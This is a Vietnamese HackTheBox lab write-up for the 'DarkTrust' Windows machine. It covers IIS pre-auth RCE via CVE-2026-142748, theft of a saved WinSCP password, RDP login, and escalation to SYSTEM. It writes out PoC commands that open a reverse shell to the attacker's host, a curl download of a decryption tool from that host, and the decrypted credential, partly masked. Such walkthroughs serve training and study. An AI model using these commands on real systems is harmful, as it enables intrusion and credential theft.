![image](https://hackmd.io/_uploads/ryiYnk2emg.png)
# Machine info
Đây là máy đang active trên HackTheBox, ở phần `Machine Info` cũng đã sâu cho ta cả hướng đi của máy này
> WriteUp sặc mùi AI hỗ trợ nhé =))
# Recon
## nmap
Bắt đầu bằng một full TCP SYN scan toàn bộ 65535 port để không bỏ sót dịch vụ nào. Cờ `-n` tắt phân giải DNS (nhanh hơn), `-sS` là SYN scan (half-open, kín đáo hơn), `-p-` quét toàn bộ port
```
┌──(kali㉿kali)-[~]
└─$ sudo nmap -n -sS -p- 10.129.x.x
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-12 20:32 EST
Nmap scan report for 10.129.x.x
Host is up (0.061s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT     STATE SERVICE
443/tcp  open  https
3389/tcp open  ms-wbt-server

Nmap done: 1 IP address (1 host up) scanned in 113.44 seconds
```
Chỉ có **443 (HTTPS)** và **3389 (RDP)**. Điều này gợi ý ngay rằng điểm vào ban đầu gần như chắc chắn nằm ở web service, còn RDP sẽ là nơi ta quay lại sau khi có credential

Tiếp theo chạy script + version detection trên đúng 2 port đã mở để lấy chi tiết:
```
┌──(kali㉿kali)-[~]
└─$ sudo nmap -p443,3389 -sCV 10.129.x.x
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-12 20:35 EST
Nmap scan report for 10.129.x.x
Host is up (0.063s latency).

PORT     STATE SERVICE            VERSION
443/tcp  open  ssl/http           Microsoft IIS httpd 10.0
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DarkTrust
| Subject Alternative Name: DNS:DarkTrust
| Not valid before: 2026-12-10T05:40:49
|_Not valid after:  2126-12-10T05:50:44
|_http-server-header: Microsoft-IIS/10.0
|_http-title: DarkTrust Advisory
| http-methods:
|_  Potentially risky methods: TRACE
| tls-alpn:
|_  http/1.1
3389/tcp open  ssl/ms-wbt-server
| ssl-cert: Subject: commonName=DarkTrust
| Not valid before: 2026-12-08T15:20:03
|_Not valid after:  2027-06-09T15:20:03
| rdp-ntlm-info:
|   Target_Name: DARKTRUST
|   NetBIOS_Domain_Name: DARKTRUST
|   NetBIOS_Computer_Name: DARKTRUST
|   DNS_Domain_Name: DarkTrust
|   DNS_Computer_Name: DarkTrust
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-13T01:34:56+00:00
|_ssl-date: TLS randomness does not represent time
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: -1m46s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 94.07 seconds
```

Có khá nhiều thông tin quan trọng rút ra từ đây:
- Web server là **Microsoft IIS 10.0**, title trang là `DarkTrust Advisory`. Method `TRACE` được bật
- Trường `rdp-ntlm-info` của RDP tiết lộ `Product_Version: 10.0.26100`. Build `26100` tương ứng với **Windows Server 2025 / Windows 11 24H2**. Đây là mảnh ghép quan trọng để chọn exploit privesc về sau
- Hostname `DARKTRUST`, không có dấu hiệu join vào domain nào khác (NetBIOS domain trùng tên máy) → đây là máy **standalone**, không phải AD

![image](https://hackmd.io/_uploads/S1DHKuogXl.png)

Add host vào `/etc/hosts` để tiện truy cập bằng doamin:
```
echo "10.129.x.x darktrust.htb" | sudo tee -a /etc/hosts
```
![image](https://hackmd.io/_uploads/Hy9-9djgmg.png)
# Foothold — CVE-2026-142748 (NemesIIS)
## Xác định điều kiện khai thác
Vì bề mặt tấn công chỉ còn IIS, và đây là một máy mới, ta nghĩ ngay tới lỗ hổng IIS nghiêm trọng gần đây: **CVE-2026-142748 (NemesIIS)**. Trước khi bắn PoC, cần xác nhận target thỏa mãn điều kiện khai thác:
- Sử dụng **IIS server** -> thỏa (nmap xác nhận Microsoft-IIS/10.0)
- Chạy trên **.NET Framework** trong khoảng bị ảnh hưởng (.NET Framework 3.5 và từ 4.6.2 đến 4.8.1 đều dính)

![image](https://hackmd.io/_uploads/Sy4bodolXg.png)
### Tổng quan nhanh CVE-2026-142748 — NemesIIS
Đây là một lỗ hổng cực kỳ nghiêm trọng trên IIS Server chạy ASP.NET (.NET Framework). Nó cho phép attacker **RCE pre-auth** — thực thi mã tùy ý trên máy chủ chỉ bằng một HTTP request, **không cần xác thực**

Về bản chất kỹ thuật, đây là lỗi **Code Injection** trong quy trình biên dịch động (dynamic compilation) của ASP.NET, được ghép lại từ một chuỗi tấn công (attack chain):

- **Path traversal:** tuồn ký tự "cấm" vào đường dẫn thông qua cơ chế *Cookieless Session Rewrite* kết hợp *stale query pointer*. Bằng cách dùng định dạng cookieless (`/(S(...))/`) kèm `..`, attacker làm lệch con trỏ phân tách URL của IIS, qua đó lén đưa được các ký tự nguy hiểm như dấu ngoặc kép cong (`"`, `"`) và ký tự ngắt dòng Unicode vào đường dẫn mà tầng normalize của Windows không chặn
- **Code injection vào VB.NET:** bộ biên dịch động ghi thẳng đường dẫn chứa các ký tự lạ này vào chỉ thị `#ExternalSource` mà không escape/lọc. Hệ quả là chuỗi bị "thoát" (string escape), biến phần đuôi URL thành **mã lệnh VB.NET** được máy chủ compile và thực thi trực tiếp.

Nói cách khác: attacker ép ASP.NET sinh ra một file nguồn tạm chứa code do attacker kiểm soát, rồi IIS tự biên dịch và chạy nó dưới quyền của application pool
## Thực thi PoC
Dùng PoC của [portbuster1337](https://gist.github.com/portbuster1337/c303b9892066d2ce2b4c36b5fdd769f2) để kiểm chứng RCE với lệnh mặc định `whoami`:
```
┌──(kali㉿kali)-[~/Desktop]
└─$ python3 poc.py --target https://darktrust.htb
[*] CVE-2026-142748 PoC
[*] target: https://darktrust.htb
[*] command: 'whoami'
[*] sink: response
[*] payload length (decoded): 728
[*] stock WinSxS chain: auto roots=[('', '')] candidates=21
[*]   trying app_root='' request_prefix=''

--SNIP--
[*] [winsxs/root/8.7] HTTP 200  Server='Microsoft-IIS/10.0'  bytes=0
[+] COMMAND EXECUTED
darktrust\svc_web
```
RCE đã hoạt động. Ta đang chạy lệnh dưới context `darktrust\svc_web` — chính là service account của application pool IIS, đúng như dự đoán
### Vấn đề: chỉ chạy được `whoami`
Khi thử chuyển sang chế độ reverse shell / callback, mọi lệnh khác ngoài `whoami` đều không ra kết quả:
```
┌──(kali㉿kali)-[~/Desktop]
└─$ python3 poc.py -t https://darktrust.htb --insecure --sink callback --callback-host 10.10.x.x --listen-port 4444 --listen
```
Nguyên nhân thường gặp với lớp PoC "sink=response": payload bị giới hạn độ dài/encoding, hoặc sink hứng output không phù hợp với lệnh có output dài hay lệnh mở socket. Thay vì vật lộn với PoC này, chuyển sang bản PoC khác mà [HackTheBox gợi ý](https://github.com/dinosn/CVE-2026-142748-htb-lab), bản này tách **two-stage**: stage 1 ép target fetch stage 2, stage 2 mở reverse shell
### Reverse shell qua PoC của dinosn
```
┌──(kali㉿kali)-[~/Desktop]
└─$ python3 poc.py --target https://darktrust.htb --insecure --callback 10.10.15.80:1234 --shell 10.10.x.x:4444
[*] second stage on port 1234, shell listener on port 4444
[*] second stage fetched by 10.129.xx.x
[*] request answered: 500 Internal Server Error
[*] shell connected from 10.129.x.x
[*] shell is up: type commands, exit-shell to close

C:\>
```
Lưu ý: response `500 Internal Server Error` ở đây là bình thường — việc inject code làm pipeline biên dịch của ASP.NET ném exception, nhưng code reverse shell đã kịp chạy trước đó. Ta đã có shell interactive dưới quyền `svc_web`
# User flag — Lateral movement qua WinSCP
## Enum và phát hiện WinSCP
Enum hệ thống phát hiện **WinSCP** được cài đặt. Đây là một mục tiêu kinh điển cho [lateral movement](https://az4n6.blogspot.com/2020/02/detecting-laterial-movment-with-winscp.html) thông qua file `WinSCP.ini`

> Nếu quản trị viên lưu sẵn phiên đăng nhập (Saved Sessions) vào `WinSCP.ini` thay vì Registry, attacker có thể đọc file này và giải mã chuỗi mật khẩu để lấy tài khoản SSH/SFTP, từ đó nhảy sang các server/tài khoản khác

Điểm mấu chốt cần hiểu về cơ chế này: WinSCP **không** mã hóa mật khẩu đã lưu một cách an toàn. Nó chỉ dùng một thuật toán obfuscation (XOR với một flag + hằng số magic, trộn thêm username và hostname). Đây không phải mã hóa thực sự — bất kỳ ai đọc được chuỗi obfuscated cùng với username và hostname đều **giải ngược ra plaintext** được, bằng các công cụ như `LaZagne`, `WinSCPpass`, hay script chuyên dụng
![image](https://hackmd.io/_uploads/rk1-hRslXl.png)
## Giải mã credential
Kéo công cụ giải mã về máy target rồi feed vào đúng ba tham số mà thuật toán cần (`hostname`, `username`, `chuỗi obfuscated` lấy từ `WinSCP.ini`):
```
C:\Windows\Temp> curl -o b.exe http://10.10.15.80:8888/winscppasswd.exe
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100 2151k  100 2151k    0     0  1395k      0  0:00:01  0:00:01 --:--:-- 1396k

C:\Windows\Temp> b.exe dc.darktrust.htb sarah A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B2531***
eHZGymcLk****
```
## Login via RDP
Vì RDP (3389) đã mở từ phần recon, đây là đường logic để biến credential vừa lấy thành một phiên tương tác đầy đủ. Dùng `xfreerdp` với `/cert:ignore` để bỏ qua cảnh báo self-signed cert:
```
xfreerdp /v:10.129.x.x /u:sarah /p:'eHZGymcLk***' /cert:ignore
```
Khi remote vào, ta chỉ có một phiên cmd user bình thường, không có quyền cao. Đây là chỗ để đọc **user flag**.
![image](https://hackmd.io/_uploads/Hk3Dek3gml.png)
# Root — CVE-2026-88235 (TrustFall)
## Enumerate
Từ phần recon ta đã biết máy chạy **Windows Server 2025 build 26100**. Build này dính **CVE-2026-88235 (TrustFall)** — một lỗ hổng leo thang đặc quyền cho phép đi thẳng từ user thường lên **SYSTEM**

Vì là máy standalone (không AD) nên không cần enum phức tạp, chỉ cần một đường privesc local là đủ
## Privilege Escalation lên SYSTEM
Tham khảo PoC của [wa6n3r](https://github.com/wa6n3r/CVE-2026-88235) để leo quyền

Vấn đề đầu tiên gặp phải: tải tool về nhưng folder `Temp` không ghi được file (thường do AppLocker / quyền NTFS bị siết trên thư mục đó)
![image](https://hackmd.io/_uploads/H1lfwtJ3gmx.png)

Xử lý đơn giản bằng cách chuyển sang một thư mục world-writable khác, ở đây là `C:\Users\Public`:
![image](https://hackmd.io/_uploads/HyJFt1hgQe.png)

Chạy PoC từ `Public`, leo thẳng lên **SYSTEM** thành công và đọc **root flag**:
![image](https://hackmd.io/_uploads/rJbzqy3lXx.png)
––––––––––––––––––––– DarkTrust has been Pwned! –––––––––––––––––––––
![image](https://hackmd.io/_uploads/HyuSRk3gQg.png)
